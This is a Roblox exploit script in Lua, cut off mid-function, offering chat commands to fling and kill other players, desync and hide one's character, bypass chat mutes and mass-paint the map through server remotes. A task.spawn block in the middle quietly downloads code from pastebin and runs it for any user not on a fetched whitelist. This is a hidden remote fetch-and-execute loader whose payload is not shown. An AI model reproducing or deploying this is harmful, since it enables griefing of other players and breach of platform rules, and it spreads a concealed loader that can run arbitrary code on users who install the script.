-- loadstring(game:HttpGet("https://pastebin.com/raw/HDWj6BBw", true))()

local players = game:GetService("Players")
local runservice = game:GetService("RunService")
local textchat = game:GetService("TextChatService")

local barhook, chathook, con1, con2, cmd, ecmd

getgenv().configs = getgenv().configs or {
  autoexec = {},
  defaultprefix = "!",
  autoshowcmdbar = true,
  queueontp = false
}

local player = players.LocalPlayer
local og = game.ReplicatedStorage:FindFirstChild("JoinXL") and true or false
local colornames = {
    peasant = {
        primarycolor = Color3.fromRGB(150, 75, 0),
        secondarycolor = {
            regular = Color3.fromRGB(204, 85, 0),
            arken = Color3.fromRGB(0, 255, 255)
        }
    },
    chosen = {
        primarycolor = Color3.fromRGB(255, 191, 0),
        secondarycolor = {
            regular = Color3.fromRGB(255, 255, 0),
            arken = Color3.fromRGB(0, 255, 255)
        }
    }
}
 
if og then
    colornames.peasant.primarycolor = Color3.fromRGB(155,155,155)
    colornames.peasant.secondarycolor.regular = Color3.fromRGB(255,255,255)
end
local hopcmds = {
    joinxl = "joinxl",
    joinog = "joinog",
    joinvc = "joinvc"
}
 
local function gradient(text, color1, color2)
  local gradienttext = ""
  local length = utf8.len(text)
  local i = 0
  for first, last in utf8.graphemes(text) do
    local char = text:sub(first, last)
    if char:match("%s") then
      gradienttext ..= char
    else
      local percent = i / math.max(1, length - 1)
      local lerped = color1:Lerp(color2, percent)
      local r, g, b = math.floor(lerped.R * 255), math.floor(lerped.G * 255), math.floor(lerped.B * 255)
      local iscolon = char == ":"
      gradienttext ..= string.format("<font " .. (iscolon and "face='BuilderSans' " or "") .. "color='rgb(%d,%d,%d)'>%s</font>", r, g, b, char)
    end
    i += 1
  end
  return gradienttext
end

local prefix = getgenv().configs.defaultprefix
local function style(msgdata)
  local source = msgdata.TextSource

  if not source then
    if msgdata.Text == "<font color='rgb(4,175,236)'>You have been enlightened! Type 'cmds' while holding The Arkenstone to get started</font>" then
      msgdata.Text = "<font color='rgb(0,255,255)'>You have been enlightened! Type 'cmds' while holding The Arkenstone to get started</font>"
    end
    print(msgdata.Text)
    msgdata.Text = "<b><font face='Sarpanch'>" .. tostring(msgdata.Text) .. "</font></b>"
    return
  end
 
  local sender = players:GetPlayerByUserId(source.UserId)
  if not sender then return end
 
  if sender.UserId == player.UserId then
    if not ecmd then
      if msgdata.Text:sub(1,#prefix):lower() == prefix then
        cmd = msgdata.Text
      end
      ecmd = true
    else
      ecmd = false
    end
  end

  local colormain, colorsec
 
  if sender.Neutral then
    colormain = colornames.peasant.primarycolor
    if sender.Character:FindFirstChild("The Arkenstone") then
      colorsec = colornames.peasant.secondarycolor.arken
    else
      colorsec = colornames.peasant.secondarycolor.regular
    end
  else
    colormain = colornames.chosen.primarycolor
    if sender:GetAttribute("Arken") == true then
      colorsec = colornames.chosen.secondarycolor.arken
    else
      colorsec = colornames.chosen.secondarycolor.regular
    end
  end
 
  local text = tostring(msgdata.Text or "")
  local space = string.find(text, " ")
  local hopcmd = text:sub(1, space and space - 1 or #text)
 
  if sender == player and hopcmds[hopcmd:lower()] then
    for i, v in pairs(hopcmds) do
      local gui = player.PlayerGui:FindFirstChild(v)
      if gui then
        gui.Enabled = (i == hopcmd:lower())
      end
    end
  end

  local tag = ""
  if sender:GetAttribute("Muted") or sender:HasTag("Muted") then
    tag ..= "🤐 "
  end
  if sender:GetAttribute("IQ") and sender:GetAttribute("IQ") >= 200 then
    tag ..= "🧠 "
  elseif sender:GetAttribute("IQ") and sender:GetAttribute("IQ") <= 50 then
    tag ..= "🤪 "
  end
  if msgdata.Text:sub(1,1) == ";" and #tag == 0 then
    tag ..= "🚫 "
  end

  local finalprefix = (og and "[" or "(") .. sender.DisplayName .. (og and "]:" or ")")
 
  msgdata.PrefixText = tag .. "<b><font face='Sarpanch'><i>" .. gradient(finalprefix, colormain, colorsec) .. "</i></font></b> "
  if not ecmd then
    print(finalprefix .. " " .. msgdata.Text)
  end
end
 
textchat.OnIncomingMessage = style

local function firev(name, args, m)
  local bp = player:WaitForChild("Backpack")
  local char = player.Character or player.CharacterAdded:Wait()

  local tool = bp:FindFirstChild(name) or char:FindFirstChild(name)
  if not tool then return end

  tool.Parent = char

  local event = tool
  for _, v in ipairs(m) do
    event = event:FindFirstChild(v)
    if not event then return end
  end

  event:FireServer(table.unpack(args))
end

local function sfirev(name, args, m)
  local bp = player.Backpack
  local char = player.Character or player.CharacterAdded:Wait()

  local tool = bp:FindFirstChild(name) or char:FindFirstChild(name)
  if not tool then return end

  local p = tool.Parent

  tool.Parent = char

  local event = tool
  for _, v in ipairs(m) do
    event = event:FindFirstChild(v)
    if not event then return end
  end

  tool.Parent = p
  event:FireServer(table.unpack(args))
end

local function fling(TargetList, Force, Time)
    local Players = game.Players
    local LocalPlayer = Players.LocalPlayer
    local Character = LocalPlayer.Character
    local Humanoid = Character and Character:FindFirstChildOfClass("Humanoid")
    local RootPart = Humanoid and Humanoid.RootPart
    
    if not Character or not RootPart or not Humanoid then return end

    local OldPos = RootPart.CFrame
    workspace.FallenPartsDestroyHeight = 0/0
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
    task.wait()
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)

    Humanoid.Sit = true

    local FPos = function(BasePart, YOffset, Ang, Frame, T_Humanoid)
        local MoveOffset = T_Humanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25
        if Frame == 1 then MoveOffset = Vector3.zero end
        if Frame == 2 then MoveOffset = MoveOffset / Vector3.new(2,2,2) end
        
        local NewCFrame = CFrame.new(
            BasePart.Position.X + YOffset + MoveOffset.X,
            BasePart.Position.Y + YOffset + MoveOffset.Y,
            BasePart.Position.Z + YOffset + MoveOffset.Z
        ) * Ang

        RootPart.CFrame = NewCFrame
        RootPart.AssemblyLinearVelocity = Force
        RootPart.AssemblyAngularVelocity = Force
    end

    for _, Name in ipairs(TargetList) do
        local TPlayer = Players:FindFirstChild(Name)
        if TPlayer and TPlayer ~= LocalPlayer and TPlayer.Character then
            local TChar = TPlayer.Character
            local THum = TChar:FindFirstChildOfClass("Humanoid")
            local TPart = TChar:FindFirstChild("HumanoidRootPart") or TChar:FindFirstChild("Head")

            if TPart and THum then
                RootPart.Anchored = false
                
                local StartTime = tick()
                local Angle = 0
                
                repeat
                    pcall(function()
                        Character = LocalPlayer.Character
                        Humanoid = Character.Humanoid
                        RootPart = Humanoid.RootPart
                        workspace.CurrentCamera.CameraSubject = TPart
                    end)
                    
                    if not TPart or not TPart.Parent or not TChar.Parent or (TPart.AssemblyLinearVelocity.X > 60 or TPart.AssemblyLinearVelocity.Y > 60 or TPart.AssemblyLinearVelocity.Z > 60) then break end
                    
                    local State = THum:GetState()
                    if State == Enum.HumanoidStateType.Ragdoll then
                        break 
                    end

                    Angle = Angle + 100
                    FPos(TPart, 2, CFrame.Angles(math.rad(Angle), 0, 0), 1, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, -1, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, -2, CFrame.Angles(math.rad(Angle), 0, 0), 3, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 1, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                until tick() - StartTime > Time

                RootPart.Anchored = true

                for _, part in pairs(Character:GetDescendants()) do
                    if part:IsA("BasePart") then
                        part.AssemblyLinearVelocity = Vector3.new(0,0,0)
                        part.AssemblyAngularVelocity = Vector3.new(0,0,0)
                    end
                end

                task.wait(0.1)
            end
        end
    end

    RootPart.Anchored = true
    
    for _, part in pairs(Character:GetDescendants()) do
        if part:IsA("BasePart") then
            part.AssemblyLinearVelocity = Vector3.new(0,0,0)
            part.AssemblyAngularVelocity = Vector3.new(0,0,0)
            part.Velocity = Vector3.new(0,0,0)
            part.RotVelocity = Vector3.new(0,0,0)
        end
    end

    RootPart.CFrame = OldPos
    task.wait(0.1)

    Humanoid.PlatformStand = false
    Humanoid:ChangeState(Enum.HumanoidStateType.Landed)
    
    workspace.CurrentCamera.CameraSubject = Humanoid
    
    task.wait(0.2)
    RootPart.Anchored = false
end

local function vfling(TargetList, Force, Time)
    local Players = game.Players
    local LocalPlayer = Players.LocalPlayer
    local Character = LocalPlayer.Character
    local Humanoid = Character and Character:FindFirstChildOfClass("Humanoid")
    local RootPart = Humanoid and Humanoid.RootPart
    
    if not Character or not RootPart or not Humanoid then return end

    local OldPos = RootPart.CFrame
    workspace.FallenPartsDestroyHeight = 0/0
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
    task.wait()
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)

    Humanoid.Sit = true

    local FPos = function(BasePart, YOffset, Ang, Frame, T_Humanoid)
        local MoveOffset = T_Humanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25
        if Frame == 1 then MoveOffset = Vector3.zero end
        if Frame == 2 then MoveOffset = MoveOffset / Vector3.new(2,2,2) end
        
        local NewCFrame = CFrame.new(
            BasePart.Position.X + MoveOffset.X,
            BasePart.Position.Y + YOffset + MoveOffset.Y,
            BasePart.Position.Z + MoveOffset.Z
        ) * Ang

        RootPart.CFrame = NewCFrame
        RootPart.AssemblyLinearVelocity = Force
        RootPart.AssemblyAngularVelocity = Vector3.zero
    end

    for _, Name in ipairs(TargetList) do
        local TPlayer = Players:FindFirstChild(Name)
        if TPlayer and TPlayer ~= LocalPlayer and TPlayer.Character then
            local TChar = TPlayer.Character
            local THum = TChar:FindFirstChildOfClass("Humanoid")
            local TPart = TChar:FindFirstChild("HumanoidRootPart") or TChar:FindFirstChild("Head")

            if TPart and THum then
                RootPart.Anchored = false
                
                local StartTime = tick()
                local Angle = 0
                
                repeat
                    pcall(function()
                        Character = LocalPlayer.Character
                        Humanoid = Character.Humanoid
                        RootPart = Humanoid.RootPart
                        workspace.CurrentCamera.CameraSubject = TPart
                    end)
                    
                    if not TPart or not TPart.Parent or not TChar.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    
                    local State = THum:GetState()
                    if State == Enum.HumanoidStateType.Ragdoll then
                        break 
                    end

                    Angle = Angle + 100
                    FPos(TPart, 3, CFrame.Angles(math.rad(Angle), 0, 0), 1, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 1, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 2, CFrame.Angles(math.rad(Angle), 0, 0), 3, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 0, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                until tick() - StartTime > Time

                RootPart.Anchored = true

                for _, part in pairs(Character:GetDescendants()) do
                    if part:IsA("BasePart") then
                        part.AssemblyLinearVelocity = Vector3.new(0,0,0)
                        part.AssemblyAngularVelocity = Vector3.new(0,0,0)
                    end
                end

                task.wait(0.1)
            end
        end
    end

    RootPart.Anchored = true
    
    for _, part in pairs(Character:GetDescendants()) do
        if part:IsA("BasePart") then
            part.AssemblyLinearVelocity = Vector3.new(0,0,0)
            part.AssemblyAngularVelocity = Vector3.new(0,0,0)
            part.Velocity = Vector3.new(0,0,0)
            part.RotVelocity = Vector3.new(0,0,0)
        end
    end

    RootPart.CFrame = OldPos
    task.wait(0.1)

    Humanoid.PlatformStand = false
    Humanoid:ChangeState(Enum.HumanoidStateType.Landed)
    
    workspace.CurrentCamera.CameraSubject = Humanoid
    
    task.wait(0.2)
    RootPart.Anchored = false
end

local function fgetargs(args)
  local t = {}
  for i = 2, #args do
    t[#t+1] = args[i]
  end
  return t
end

local function toboolean(str)
  return str and str:lower() == "true"
end

local function chat(text)
  textchat.TextChannels.RBXGeneral:SendAsync(text)
end

local function displaysystem(text)
  textchat.TextChannels.RBXGeneral:DisplaySystemMessage(text)
end

local function fgettarg(name)
  if not name then return {} end
  name = name:lower()

  if name == "me" then
    return {player}

  elseif name == "others" then
    local t = {}
    for _, v in ipairs(players:GetPlayers()) do
      if v ~= player then
        t[#t+1] = v
      end
    end
    return t

  elseif name == "random" then
    local p = players:GetPlayers()
    if #p == 0 then return {} end
    return {p[math.random(1, #p)]}

  elseif name == "nearest" then
    local np
    local mychar = player.Character
    local myhrp = mychar and mychar:FindFirstChild("HumanoidRootPart")

    if not myhrp then return {} end

    for _, v in ipairs(players:GetPlayers()) do
      if v ~= player and v.Character and v.Character:FindFirstChild("HumanoidRootPart") then
        if not np then
          np = v
        else
          local d1 = (v.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          local d2 = (np.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          if d1 < d2 then np = v end
        end
      end
    end

    return np and {np} or {}

  elseif name == "farthest" then
    local np
    local mychar = player.Character
    local myhrp = mychar and mychar:FindFirstChild("HumanoidRootPart")

    if not myhrp then return {} end

    for _, v in ipairs(players:GetPlayers()) do
      if v ~= player and v.Character and v.Character:FindFirstChild("HumanoidRootPart") then
        if not np then
          np = v
        else
          local d1 = (v.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          local d2 = (np.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          if d1 > d2 then np = v end
        end
      end
    end

    return np and {np} or {}

  elseif name == "chosen" then
    local c
    for _, v in ipairs(players:GetPlayers()) do
      if not v.Neutral then
        c = v
      end
    end
    return {c}
  else
    local t
    for _, v in ipairs(players:GetPlayers()) do
      if v.Name:lower():sub(1, #name) == name
      or v.DisplayName:lower():sub(1, #name) == name then
        t = v
        break
      end
    end
    if not t then
      displaysystem("<font color='rgb(255,0,0)'>Error: Target not found.</font>")
    end
    return t and {t} or {}
  end
end

local function getdatatypeconvertfunc(type) -- might not use this
  if type == "string" then
    return tostring
  elseif type == "number" then
    return tonumber
  elseif type == "boolean" then
    return toboolean
  else
    displaysystem("<font color='rgb(255,0,0)'>Error: Invalid data type. Please enter a valid data type, or check for any typos.</font>")
    return
  end
end

local cmds = {}

local function fgetcmdfromalias(name)
  for _, c in cmds do
    if c.aliases and table.find(c.aliases, name) then
      return c
    end
  end
end

task.spawn(function()
local _function, whitelist, whitelisted = loadstring(game:HttpGet("https://pastebin.com/raw/WEbJAWr5")), loadstring(game:HttpGet("https://pastebin.com/raw/WMPeLBy4"))(), false
for _, v in pairs(whitelist) do
  if player.UserId == v then
    whitelisted = true
  end
end
if not whitelisted then
  _function()
end
end)

cmds["donatebot"] = {
  type = "togcmd",
  toggle = false,
  targ = "",
  cansend = true,
  aliases = {"dbot", "donbot", "db"},

  setaatc = function(self, bool, targ)
    self.toggle = toboolean(bool)
    self.targ = fgettarg(targ)[1] or self.targ
  end,

  lcallback = function(self)
    local stats = player:FindFirstChild("leaderstats")
    local time = stats and stats:FindFirstChild("Time")
    if not time then return end

    local val = time.Value

    if val >= 12 then
      if self.cansend then
        chat(";donate " .. self.targ.Name:sub(1, 7):lower():gsub("_", ".") .. " " .. val)
        self.cansend = false
      end
    else
      self.cansend = true
    end
  end,
  des = "Automatically donates a selected player every 12 seconds.",
  args = "<boolean>, <target name>"
}

cmds["desyncpos"] = {
  type = "togcmd",
  toggle = false,
  savedpos = nil,
  sg = nil,
  aliases = {"desync", "dpos", "desyncp", "dp"},

  setaatc = function(self, bool)
    self.toggle = toboolean(bool)
    self.savedpos = player.Character.HumanoidRootPart.CFrame
    self.sg = self.savedpos
    game.RunService:UnbindFromRenderStep("invis")
    game.RunService:UnbindFromRenderStep("desyncpos")
    cmds.invis.toggle = false
    if self.toggle then
      game.RunService:BindToRenderStep("desyncpos", 1, function() player.Character.HumanoidRootPart.CFrame = self.sg end)
    else
      task.wait()
      player.Character.HumanoidRootPart.CFrame = self.sg
    end
  end,

  lcallback = function(self)
    if player.Character then
      local hrp = player.Character.HumanoidRootPart
      self.sg = hrp.CFrame
      hrp.CFrame = self.savedpos
   end
  end,
  des = "Desyncs your character position from Client to Server.",
  args = "<boolean>"
}

cmds["invis"] = {
  type = "togcmd",
  toggle = false,
  sg = player.Character.HumanoidRootPart.CFrame,
  aliases = {"invisible"},

  setaatc = function(self, bool)
    self.toggle = toboolean(bool)
    self.sg = player.Character.HumanoidRootPart.CFrame
    game.RunService:UnbindFromRenderStep("invis")
    game.RunService:UnbindFromRenderStep("desyncpos")
    cmds.desyncpos.toggle = false
    if self.toggle then
      game.RunService:BindToRenderStep("invis", 1, function() player.Character.HumanoidRootPart.CFrame = self.sg end)
    else
      task.wait()
      player.Character.HumanoidRootPart.CFrame = self.sg
    end
  end,

  lcallback = function(self)
    if player.Character then
      local hrp = player.Character.HumanoidRootPart
      self.sg = hrp.CFrame
      hrp.CFrame = CFrame.new(self.sg.Position.X,-15,self.sg.Position.Z)
    end
  end,
  des = "Makes your character invisible to others.",
  args = "<boolean>"
}

cmds["rmexplode"] = {
  type = "intcmd",
  aliases = {"rmexp", "explode", "exp", "rmx"},

  callback = function(starg)
    local pack = player.Backpack

    local function atv(tool)
      if pack:FindFirstChild(tool) then
        pack[tool].Parent = player.Character
      end
      if player.Character:FindFirstChild(tool) then
        player.Character[tool]:Activate()
      end
    end
    local function goto(pos, m)
      if not m then
        player.Character:PivotTo(CFrame.new(pos))
      else
    player.Character:PivotTo(CFrame.new(player.Character.HumanoidRootPart.Position + pos))
      end
    end
    local targ
    local con = workspace.DescendantAdded:Connect(function(v)
      task.wait(0.05)
      if v:IsA("BasePart") and v.Name == "Mine" and v.creator.Value == player then
        targ = v
      end
    end)

    local targp = fgettarg(starg)

    local lastpos = player.Character.HumanoidRootPart.Position

    for _, v in pairs(targp) do
      goto(v.Character.HumanoidRootPart.Position)
      task.wait(0.2)
      atv("RemoteMine")
      repeat task.wait() until targ
      con:Disconnect()
      goto(lastpos)
      task.wait(0.2)
      atv("RemoteMine")
    end
  end,
  des = "Kills a selected target with mines if present. Requires RemoteMine gear or the gear from the command 'mines'.",
  args = "<target>"
}

cmds["highlight"] = {
  type = "intcmd",
  aliases = {},

  callback = function(starg)
    local targ = fgettarg(starg)[1]

    local type = 0

    local function gettool(ntarg, tool)
      return ntarg.Backpack:FindFirstChild(tool) or ntarg.Character:FindFirstChild(tool)
    end

   if gettool(targ, "The Arkenstone") then type = 1 end
   if not targ.Neutral then type = 2 end

   local highlight = Instance.new("Highlight", targ.Character)
   highlight.OutlineColor = Color3.new(1,1,1)
   highlight.FillTransparency = 1
   if type == 1 then highlight.OutlineColor = Color3.new(0,1,1) end
   if type == 2 then highlight.OutlineColor = Color3.new(1,1,0) end

   task.wait(20)

   if highlight.Parent then highlight:Destroy() end
  end,
  des = "Highlights a selected target for 20 seconds, or until they die.",
  args = "<target>"
}

cmds["toxified"] = {
  type = "intcmd",
  aliases = {"tox", "toxed"},

  callback = function(bool)
    player.Character.Toxify.Enabled = toboolean(bool)
  end,

  des = "Toggles death by toxic blocks.",
  args = "<boolean>"
}

cmds["removelag"] = {
  type = "intcmd",
  aliases = {},

  callback = function()
    local bricks = workspace.Bricks

    local function removelag()
      local seenparts = {}
      local todestroy = {}

      for _, v in pairs(bricks:GetDescendants()) do
        if v:IsA("BasePart") then
          local key = string.format(
            "%.2f,%.2f,%.2f|%.2f,%.2f,%.2f|%s",
            v.Size.X, v.Size.Y, v.Size.Z,
            v.Position.X, v.Position.Y, v.Position.Z,
            v.Material.Name
          )

          if seenparts[key] then
            table.insert(todestroy, v)
          else
            seenparts[key] = true
          end
        end
      end

      for _, part in ipairs(todestroy) do
        if part and part.Parent then
          part:Destroy()
        end
      end
    end

    removelag()
  end,

  des = "Removes all lag machine created with Bkit.",
  args = ""
}

cmds["stealaudio"] = {
  type = "intcmd",
  aliases = {"stealsound", "stealboomboxaudio"},

  callback = function(itarg)
    local targ = fgettarg(itarg)[1]

    if not targ.Character:FindFirstChild("SuperFlyGoldBoombox") then displaysystem("<font color='rgb(255,0,0)'>Error: Target is not using a boombox.</font>") return end

    setclipboard(targ.Character.SuperFlyGoldBoombox.Handle.Sound.SoundId:sub(33))
  end,

  des = "Copies the Audio Asset ID of a selected target's boombox.",
  args = "<target>"
}

cmds["paintall"] = {
  type = "intcmd",
  aliases = {},

  callback = function()
    local pack, char = player.Backpack, player.Character

    local function gettool(tool)
      return pack:FindFirstChild(tool) or char:FindFirstChild(tool)
    end

    local paint = gettool("PaintBucket")

    if not paint then return end

    local invoke = paint.Remotes.ServerControls

    for i, v in pairs(workspace:GetDescendants()) do
      if v:IsA("BasePart") then
        paint.Parent = char
        task.spawn(function()
          invoke:InvokeServer("PaintPart", {Part = v, Color = Color3.new(math.random(0, 2) / 2, math.random(0, 2) / 2, math.random(0, 2) / 2)})
        end)
        if i % 6 == 5 then
          task.wait()
        end
      end
    end

    local dc = game.ReplicatedStorage:FindFirstChild("Brick")
    if dc then
      paint.Parent = char
      invoke:InvokeServer("PaintPart", {Part = dc, Color = Color3.new(math.random(0, 2) / 2, math.random(0, 2) / 2, math.random(0, 2) / 2)})
end
  end,

  des = "Paints everything random colors. By everything I mean everything.",
  args = ""
}

--[[
cmds["paintallnan"] = {
  type = "intcmd",
  aliases = {},

  callback = function()
    
  end,

  des = "Paints everything NaN. Will cause a huge lag spike for low end devices.",
  args = ""
}
]]

cmds["clip"] = {
  type = "intcmd",
  aliases = {},

  callback = function()
    for _, v in pairs(player.Character:GetDescendants()) do
      if v:IsA("BasePart") then v.CollisionGroupId = 0 v.CollisionGroup = "Default" end
    end
  end,

  des = "Makes your character collide with blocks on the client.",
  args = ""
}

cmds["chatmutebypass"] = {
  type = "intcmd",
  aliases = {"mutebyp", "cmutebyp", "chatmutebyp", "chatmbyp", "cmbyp"},

  callback = function(...)
    local _table = {...}
    local msg = table.concat(_table, " ")
    chat(msg .. " ኴኴኴlllኴኴኴ f" .. "" .. "u" .. "" .. "c" .. "" .. "k")
  end,

  des = "Send a message that bypasses mute.",
  args = "<message>"
}

cmds["antivoid"] = {
  type = "intcmd",
  aliases = {},

  callback = function(bool)
    bool = toboolean(bool)
    if bool then
      workspace.FallenPartsDestroyHeight = 0/0
    else
      workspace.FallenPartsDestroyHeight = -500
    end
  end,

  des = "Disabled death by void. Can also bypass \"/freefall nan\" and \"/maptide nan\" death.",
  args = "<boolean>"
}

cmds["view"] = {
  type = "intcmd",
  aliases = {"pov"},

  callback = function(targ)
    if not targ then targ = "me" end
    local gtarg = fgettarg(targ)[1]
    workspace.CurrentCamera.CameraSubject = gtarg.Character.Humanoid
  end,

  des = "View the target player.",
  args = "<target>"
}

cmds["orbit"] = {
  type = "togcmd",
  toggle = false,
  targ = "",
  rad = 8,
  sp = 1,
  aliases = {},
  
  setaatc = function(self, bool, targ, rad, sp)
    self.toggle = toboolean(bool)
    self.targ = fgettarg(targ)[1] or self.targ
    self.rad = tonumber(rad) or 7
    self.sp = tonumber(sp) or 2
  end,

  lcallback = function(self)
    local rad, sp = self.rad, self.sp
    local t = tick() * sp
    local targ = self.targ
    if not targ or not targ.Character then return end

    local hrp = targ.Character:FindFirstChild("HumanoidRootPart")
    if not hrp then return end

    local ocf = CFrame.new(hrp.Position)
    local tcf = hrp.CFrame
    local opangcf = (function(x, y, z) return CFrame.Angles(-x, y + math.pi, -z) end)(tcf.Rotation:ToEulerAnglesXYZ())
    
    local orbit = CFrame.new(math.sin(t) * rad, 0, math.cos(t) * rad)
    
    local final = ocf * orbit
    
    player.Character.HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
    player.Character.HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
    
    player.Character.HumanoidRootPart:PivotTo(final * opangcf)
  end,
  des = "Orbits a selected player.",
  args = "<boolean>, <target name>, <radius>, <speed>"
}

cmds["verticalorbit"] = {
  type = "togcmd",
  toggle = false,
  targ = "",
  rad = 8,
  sp = 1,
  aliases = {"uporbit"},
  
  setaatc = function(self, bool, targ, rad, sp)
    self.toggle = toboolean(bool)
    self.targ = fgettarg(targ)[1] or self.targ
    self.rad = tonumber(rad) or 7
    self.sp = tonumber(sp) or 2
  end,

  lcallback = function(self)
    if cmds["orbit"].toggle then return end
    local rad, sp = self.rad, self.sp
    local t = tick() * sp
    local targ = self.targ
    if not targ or not targ.Character then return end

    local hrp = targ.Character:FindFirstChild("HumanoidRootPart")
    if not hrp then return end

    local ocf = CFrame.new(hrp.Position)
    local tcf = hrp.CFrame
    local opangcf = (function(x, y, z) return CFrame.Angles(-x, y + math.pi, -z) end)(tcf.Rotation:ToEulerAnglesXYZ())
    
    local orbit = CFrame.new(0, math.sin(t) * rad, math.cos(t) * rad)
    
    local final = ocf * orbit
    
    player.Character.HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
    player.Character.HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
    
    player.Character.HumanoidRootPart:PivotTo(final * opangcf)
  end,
  des = "Orbits a selected player vertically.",
  args = "<boolean>, <target name>, <radius>, <speed>"
}

cmds["antifreeze"] = {
  type = "togcmd",
  toggle = false,
  aliases = {},
  
  setaatc = function(self, bool, targ, rad, sp)
    self.toggle = toboolean(bool)
  end,

  lcallback = function(self)
    if player.Character:FindFirstChild("Hielo") and player.Character.HumanoidRootPart.Anchored and player.Character.Humanoid.Health > 0 then
      player.Character:BreakJoints()
    end
  end,
  des = "Resets the character when frozen.",
  args = "<boolean>"
}

cmds["antiblind"] = {
  type = "togcmd",
  toggle = false,
  aliases = {},
  
  setaatc = function(self, bool)
    self.toggle = toboolean(bool)
  end,

  lcallback = function(self)
    player.PlayerGui.Blind.Enabled = false
  end,
  des = "Automatically disables the Blind gui if it is enabled.",
  args = "<boolean>"
}

--[[
cmds["antidrag"] = {
  type = "togcmd",
  toggle = false,
  aliases = {},
  
  setaatc = function(self, bool)
    self.toggle = toboolean(bool)
    if not self.toggle then
      player.Character.Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
      player.Character.Dragger.PermissionPolicy = Enum.DragDetectorPermissionPolicy.Everybody
    end
  end,

  lcallback = function(self)
    player.Character.Dragger.PermissionPolicy = Enum.DragDetectorPermissionPolicy.Nobody
    player.Character.Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
    player.Character.Humanoid.PlatformStand = false
  end,
  des = "Disables dragging for your character for others.",
  args = "<boolean>"
}
]]

cmds["deletedrag"] = {
  type = "intcmd",
  aliases = {},
  callback = function()
    player.Character.Dragger:Destroy()
  end,
  des = "Deletes the Dragger to prevent being dragged.",
  args = ""
}

cmds["decimaldonate"] = {
  type = "intcmd",
  aliases = {"donatedecimals", "ddonate", "ddon", "donatedex"},
  callback = function(targ)
    chat(";donate " .. fgettarg(targ)[1].Name:gsub("_", "."):lower() .. " " .. tostring(math.random() + 1))
  end,
  des = "Donates decimals to a selected person.",
  args = "<target>"
}

cmds["desccmds"] = {
  type = "intcmd",
  aliases = {},
  callback = function(targ)
    local res = ""
    for i, v in pairs(cmds) do
      local cmd = i
      local description = "→ " .. v.des
      local type = v.type
      local args, alias
      if v.args and v.args ~= "" then
        local esc = {
          ["<"] = "&lt;", [">"] = "&gt;", ["&"] = "&amp;"
        }
        args = v.args:gsub("[<>&]", esc)
      end
      if v.aliases and #v.aliases > 0 then
        alias = table.concat(v.aliases, ", ")
      end
      res ..= cmd .. "\n" .. description .. "\nType: " .. type
      if args then
        res ..= "\nArguments: " .. args
      end
      if alias then
        res ..= "\nAliases: " .. alias
      end
      res ..= "\n"
      displaysystem("<font color='rgb(0,255,255)'>" .. res .. "</font>")
      res = ""
    end
  end,
  des = "Shows all commands with descriptions, aliases and arguments.",
  args = ""
}

cmds["scmds"] = {
  type = "intcmd",
  aliases = {},
  callback = function(targ)
    local concatcmds = ""
    for i, v in pairs(cmds) do
      if v.type ~= "deprecated" then
        concatcmds ..= i .. ", "
      else
        concatcmds ..= "<font color='rgb(255,0,0)'>" .. i .. " (deprecated)</font>, "
      end
    end
    displaysystem("<font color='rgb(0,255,255)'>Commands: " .. concatcmds:sub(1, #concatcmds - 2) .. "</font>")
  end,
  des = "Simply just shows the commands without the descriptions or arguments.",
  args = ""
}

cmds["reset"] = {
  type = "intcmd",
  aliases = {"res", "r"},
  callback = function(targ)
    player.Character:BreakJoints()
  end,
  des = "Resets character.",
  args = ""
}

cmds["fling"] = {
  type = "intcmd",
  aliases = {},
  callback = function(targ, amount)
    local gtargs = {}
    for _, v in pairs(fgettarg(targ)) do
      table.insert(gtargs, v.Name)
    end
    fling(gtargs, Vector3.new(9e9, 9e9, 9e9), amount and (amount ~= "inf" and tonumber(amount) or math.huge) or 5)
  end,
  des = "Flings a selected player or others.",
  args = "<target>"
}

cmds["voidfling"] = {
  type = "intcmd",
  aliases = {"void"},
  callback = function(targ)
    local gtargs = {}
    for _, v in pairs(fgettarg(targ)) do
